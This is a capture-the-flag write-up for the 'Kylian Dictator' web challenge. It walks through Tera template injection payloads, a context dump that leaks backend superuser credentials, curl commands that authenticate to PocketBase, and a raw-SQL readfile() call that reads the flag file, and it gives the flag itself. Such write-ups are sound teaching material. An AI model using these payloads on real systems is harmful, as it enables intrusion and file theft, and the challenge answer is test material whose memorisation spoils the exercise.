# Kylian Dictator

## Category
Web (CNCC 2026 — Final Round)

## Summary
A satirical "Popular Republic of Mbappé" state portal written in Rust/Axum with Tera
templates. The `/decrees?q=` search reflects the query into a Tera template without
escaping, giving server-side template injection (SSTI). `{{ __tera_context }}` dumps the
whole template context, leaking the internal PocketBase superuser credentials. With those
credentials we authenticate to the PocketBase "Ministry of Truth" backend and abuse its
superuser-only `/api/sql` endpoint (which runs raw SQLite) plus the `readfile()` SQL
function to read `flag.txt` straight off the PocketBase filesystem.

## Steps

1. **SSTI discovery** — `GET /decrees?q={{7*7}}` renders `49`, proving Tera SSTI.

2. **Context dump** — `GET /decrees?q={{__tera_context}}` leaks:
   ```json
   {"app_config":{"app_name":"République Populaire du Mbappé",
     "internal_services":{
       "admin_email":"chancellor@rpdmbappe.kz",
       "admin_password":"V1tess3G10ire!",
       "ministry_url":"https://ministry-of-truth.cncc-2026.xyz"}}}
   ```
   The real PocketBase for this deployment lives on the same host (`54.151.159.120:8090`).

3. **PocketBase superuser auth**:
   ```bash
   curl -s -X POST 'http://54.151.159.120:8090/api/collections/_superusers/auth-with-password' \
     -H 'Content-Type: application/json' \
     -d '{"identity":"chancellor@rpdmbappe.kz","password":"V1tess3G10ire!"}'
   ```
   This returns a superuser bearer token.

4. **Arbitrary SQL via `/api/sql`** — the backend exposes a superuser-only
   `POST /api/sql` that executes raw SQLite:
   ```bash
   curl -s -X POST 'http://54.151.159.120:8090/api/sql' \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"query":"select readfile(\"flag.txt\")"}'
   ```
   SQLite's `readfile()` reads the flag file from the PocketBase working directory.

## Reproduce
```bash
python3 FinalRound/Web/Chall/KylianDictator/solve.py
# or with explicit targets:
python3 FinalRound/Web/Chall/KylianDictator/solve.py \
  --target http://54.151.159.120:3005 \
  --pocketbase http://54.151.159.120:8090
```

## Flag
MPTC{kylian_el_dictador}
